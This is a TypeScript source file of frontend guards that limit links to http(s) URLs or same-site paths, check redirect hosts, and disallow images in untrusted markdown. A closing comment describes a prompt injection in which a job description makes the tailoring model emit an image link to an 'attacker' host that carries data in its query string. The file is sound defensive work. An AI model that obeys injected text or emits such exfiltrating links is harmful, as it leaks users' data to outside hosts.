/**
 * Guards for strings that end up in an `<a href>`.
 *
 * A stored `javascript:` (or `data:`, `vbscript:`) URL runs in this page's
 * origin when clicked. The API normalises the two fields that used to accept
 * anything (feedback `url`, job `source_url` — see
 * backend/app/services/url_safety.py); these helpers are the second layer,
 * and they also cover rows written before that validation existed.
 */

/** The value if it is an http(s) URL, else null. */
export function safeHttpUrl(value: string | null | undefined): string | null {
  const v = (value ?? '').trim()
  return /^https?:\/\/[^\s<>"']+$/i.test(v) ? v : null
}

/**
 * True when the browser would send the user to the host the consent screen
 * showed. The server checks this too; this guards against the two reading a
 * URL differently (a backslash is "/" to a browser but not to Python).
 */
export function sameHost(target: string, shown: string | undefined): boolean {
  if (!shown || target.includes('\\')) return false
  try {
    const host = new URL(target).hostname.replace(/^\[|\]$/g, '')
    return host === shown.toLowerCase().replace(/^\[|\]$/g, '')
  } catch {
    return false
  }
}

/** An http(s) URL or a same-site path (`/…`, never `//host`), else null. */
export function safeLinkOrPath(value: string | null | undefined): string | null {
  const v = (value ?? '').trim()
  if (/^\/(?!\/)[^\s<>"']*$/.test(v)) return v
  return safeHttpUrl(v)
}

/**
 * Elements react-markdown must not render for user- or model-authored
 * markdown. An image is a request to an arbitrary host the moment it renders:
 * a prompt-injected job description can make the tailoring model emit
 * `![](https://attacker/?d=…)` and the browser would deliver the query
 * string. CVs, letters and briefs have no legitimate images.
 */
export const UNTRUSTED_MARKDOWN_DISALLOWED = ['img'] as const
